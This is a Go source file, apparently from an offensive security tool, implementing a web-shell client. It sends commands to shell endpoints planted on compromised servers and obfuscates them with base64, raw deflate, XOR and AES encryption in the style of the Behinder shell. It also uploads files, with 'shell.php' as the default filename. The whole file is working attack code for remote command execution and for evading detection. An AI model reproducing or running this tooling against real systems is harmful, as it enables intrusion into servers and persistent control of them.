package webshell

import (
	"bytes"
	"compress/flate"
	"context"
	"crypto/aes"
	"crypto/cipher"
	"crypto/tls"
	"encoding/base64"
	"errors"
	"fmt"
	"io"
	"mime/multipart"
	"net/http"
	"net/url"
	"strings"
	"time"
	"unicode/utf8"
)

const (
	defaultTimeout   = 15 * time.Second
	maxResponseBytes = 8 << 20
)

// Client performs HTTP requests against a shell endpoint. A nil *Client is
// valid and behaves like NewClient(0, false).
type Client struct {
	timeout  time.Duration
	insecure bool
}

// NewClient builds a shell protocol client.
func NewClient(timeout time.Duration, insecure bool) *Client {
	if timeout <= 0 {
		timeout = defaultTimeout
	}
	return &Client{timeout: timeout, insecure: insecure}
}

// Exec sends one command through the configured protocol and returns the raw
// response body (normally the command stdout). Non-2xx statuses are errors.
func (c *Client) Exec(ctx context.Context, spec RequestSpec, command string) (string, error) {
	if strings.TrimSpace(spec.URL) == "" {
		return "", errors.New("webshell: empty url")
	}
	timeout := defaultTimeout
	insecure := spec.Insecure
	if c != nil {
		if c.timeout > 0 {
			timeout = c.timeout
		}
		insecure = insecure || c.insecure
	}
	if spec.TimeoutSeconds > 0 {
		timeout = time.Duration(spec.TimeoutSeconds) * time.Second
	}

	proto := strings.ToLower(strings.TrimSpace(spec.Protocol))
	if proto == "" {
		proto = ProtoRaw
	}
	param := strings.TrimSpace(spec.Param)
	if param == "" {
		param = "pass"
	}

	var (
		body        []byte
		contentType = "application/x-www-form-urlencoded"
	)
	switch proto {
	case ProtoCmd:
		body = []byte(url.Values{param: {command}}.Encode())
	case ProtoRaw, ProtoBase64, ProtoGzinflate, ProtoXOR, ProtoBehinder:
		code := buildExecCode(spec.ExecTemplate, command)
		switch proto {
		case ProtoRaw:
			body = []byte(url.Values{param: {code}}.Encode())
		case ProtoBase64:
			body = []byte(url.Values{param: {base64.StdEncoding.EncodeToString([]byte(code))}}.Encode())
		case ProtoGzinflate:
			raw, err := deflateRaw([]byte(code))
			if err != nil {
				return "", err
			}
			body = []byte(url.Values{param: {base64.StdEncoding.EncodeToString(raw)}}.Encode())
		case ProtoXOR:
			b := []byte(code)
			k := []byte(Key16(spec.Key))
			for i := range b {
				b[i] ^= k[(i+1)&15]
			}
			body = []byte(url.Values{param: {base64.StdEncoding.EncodeToString(b)}}.Encode())
		case ProtoBehinder:
			enc, err := encryptBehinder(code, spec.Key)
			if err != nil {
				return "", err
			}
			body = []byte(enc)
			contentType = "application/octet-stream"
		}
	default:
		return "", fmt.Errorf("webshell: unsupported protocol %q", spec.Protocol)
	}

	status, respBody, err := c.send(ctx, spec, body, contentType, timeout, insecure)
	if err != nil {
		return "", err
	}
	if status < 200 || status >= 300 {
		return "", fmt.Errorf("webshell: http %d: %s", status, clipText(string(respBody), 512))
	}
	return string(respBody), nil
}

// Ping runs a tiny echo command and verifies the marker is present.
func (c *Client) Ping(ctx context.Context, spec RequestSpec) (string, error) {
	out, err := c.Exec(ctx, spec, "echo webshell_ping_ok")
	if err != nil {
		return out, fmt.Errorf("webshell ping: %w", err)
	}
	if !strings.Contains(out, "webshell_ping_ok") {
		return out, fmt.Errorf("webshell ping: response missing marker: %s", clipText(out, 200))
	}
	return out, nil
}

// Upload posts one file as multipart/form-data. Non-2xx responses are
// returned in UploadResult.Status without an error.
func Upload(ctx context.Context, req UploadRequest) (UploadResult, error) {
	if strings.TrimSpace(req.URL) == "" {
		return UploadResult{}, errors.New("webshell: empty upload url")
	}
	field := strings.TrimSpace(req.Field)
	if field == "" {
		field = "file"
	}
	filename := strings.TrimSpace(req.Filename)
	if filename == "" {
		filename = "shell.php"
	}

	var buf bytes.Buffer
	mw := multipart.NewWriter(&buf)
	for k, v := range req.Fields {
		if err := mw.WriteField(k, v); err != nil {
			return UploadResult{}, fmt.Errorf("webshell upload: field %q: %w", k, err)
		}
	}
	fw, err := mw.CreateFormFile(field, filename)
	if err != nil {
		return UploadResult{}, fmt.Errorf("webshell upload: create form file: %w", err)
	}
	if _, err := fw.Write(req.Content); err != nil {
		return UploadResult{}, fmt.Errorf("webshell upload: write file: %w", err)
	}
	if err := mw.Close(); err != nil {
		return UploadResult{}, fmt.Errorf("webshell upload: close multipart: %w", err)
	}

	method := strings.ToUpper(strings.TrimSpace(req.Method))
	if method == "" {
		method = http.MethodPost
	}
	timeout := defaultTimeout
	if req.TimeoutSeconds > 0 {
		timeout = time.Duration(req.TimeoutSeconds) * time.Second
	}
	httpReq, err := http.NewRequestWithContext(ctx, method, req.URL, &buf)
	if err != nil {
		return UploadResult{}, fmt.Errorf("webshell upload: build request: %w", err)
	}
	httpReq.Header.Set("Content-Type", mw.FormDataContentType())
	for k, v := range req.Headers {
		if strings.TrimSpace(k) != "" {
			httpReq.Header.Set(k, v)
		}
	}

	hc := &http.Client{Timeout: timeout}
	if req.Insecure {
		hc.Transport = &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}
	}
	resp, err := hc.Do(httpReq)
	if err != nil {
		return UploadResult{}, fmt.Errorf("webshell upload: %w", err)
	}
	defer resp.Body.Close()
	data, err := io.ReadAll(io.LimitReader(resp.Body, maxResponseBytes))
	if err != nil {
		return UploadResult{Status: resp.StatusCode}, fmt.Errorf("webshell upload: read response: %w", err)
	}
	return UploadResult{Status: resp.StatusCode, Body: string(data)}, nil
}

func (c *Client) send(ctx context.Context, spec RequestSpec, body []byte, contentType string, timeout time.Duration, insecure bool) (int, []byte, error) {
	method := strings.ToUpper(strings.TrimSpace(spec.Method))
	if method == "" {
		method = http.MethodPost
	}
	u, err := url.Parse(spec.URL)
	if err != nil {
		return 0, nil, fmt.Errorf("webshell: bad url: %w", err)
	}

	var reader io.Reader
	if method == http.MethodGet || method == http.MethodHead {
		if len(body) > 0 {
			if u.RawQuery != "" {
				u.RawQuery += "&" + string(body)
			} else {
				u.RawQuery = string(body)
			}
		}
	} else {
		reader = bytes.NewReader(body)
	}

	req, err := http.NewRequestWithContext(ctx, method, u.String(), reader)
	if err != nil {
		return 0, nil, fmt.Errorf("webshell: build request: %w", err)
	}
	if reader != nil && contentType != "" {
		req.Header.Set("Content-Type", contentType)
	}
	req.Header.Set("Accept", "*/*")
	for k, v := range spec.Headers {
		if strings.TrimSpace(k) != "" {
			req.Header.Set(k, v)
		}
	}

	hc := &http.Client{Timeout: timeout}
	if insecure {
		hc.Transport = &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}
	}
	resp, err := hc.Do(req)
	if err != nil {
		return 0, nil, fmt.Errorf("webshell: request failed: %w", err)
	}
	defer resp.Body.Close()

	data, err := io.ReadAll(io.LimitReader(resp.Body, maxResponseBytes+1))
	if err != nil {
		return resp.StatusCode, data, fmt.Errorf("webshell: read response: %w", err)
	}
	if len(data) > maxResponseBytes {
		data = data[:maxResponseBytes]
	}
	return resp.StatusCode, data, nil
}

func buildExecCode(tmpl, command string) string {
	if strings.TrimSpace(tmpl) == "" {
		tmpl = DefaultExecTemplate(LangPHP)
	}
	b64 := base64.StdEncoding.EncodeToString([]byte(command))
	js := escapeJSString(command)
	asp := strings.ReplaceAll(command, `"`, `""`)
	return strings.NewReplacer(
		"{{b64}}", b64,
		"{{cmd}}", command,
		"{{js}}", js,
		"{{cmd_asp}}", asp,
	).Replace(tmpl)
}

func escapeJSString(s string) string {
	return strings.NewReplacer(
		`\`, `\\`,
		`"`, `\"`,
		"\r", `\r`,
		"\n", `\n`,
		"\t", `\t`,
	).Replace(s)
}

func deflateRaw(data []byte) ([]byte, error) {
	var buf bytes.Buffer
	zw, err := flate.NewWriter(&buf, flate.DefaultCompression)
	if err != nil {
		return nil, fmt.Errorf("webshell: deflate init: %w", err)
	}
	if _, err := zw.Write(data); err != nil {
		_ = zw.Close()
		return nil, fmt.Errorf("webshell: deflate write: %w", err)
	}
	if err := zw.Close(); err != nil {
		return nil, fmt.Errorf("webshell: deflate close: %w", err)
	}
	return buf.Bytes(), nil
}

// encryptBehinder encrypts code with AES-128-CBC (PKCS#7, zero IV) and returns
// standard base64 text. The matching PHP shell decrypts with
// openssl_decrypt($post, "AES128", $key).
func encryptBehinder(code, key string) (string, error) {
	block, err := aes.NewCipher([]byte(Key16(key)))
	if err != nil {
		return "", fmt.Errorf("webshell: aes init: %w", err)
	}
	plain := append([]byte("assert|"), []byte(code)...)
	pad := aes.BlockSize - len(plain)%aes.BlockSize
	padded := append(plain, bytes.Repeat([]byte{byte(pad)}, pad)...)
	out := make([]byte, len(padded))
	cipher.NewCBCEncrypter(block, make([]byte, aes.BlockSize)).CryptBlocks(out, padded)
	return base64.StdEncoding.EncodeToString(out), nil
}

func clipText(s string, n int) string {
	s = strings.TrimSpace(s)
	if n <= 0 || len(s) <= n {
		return s
	}
	cut := n
	for cut > 0 && !utf8.RuneStart(s[cut]) {
		cut--
	}
	return s[:cut] + "…"
}
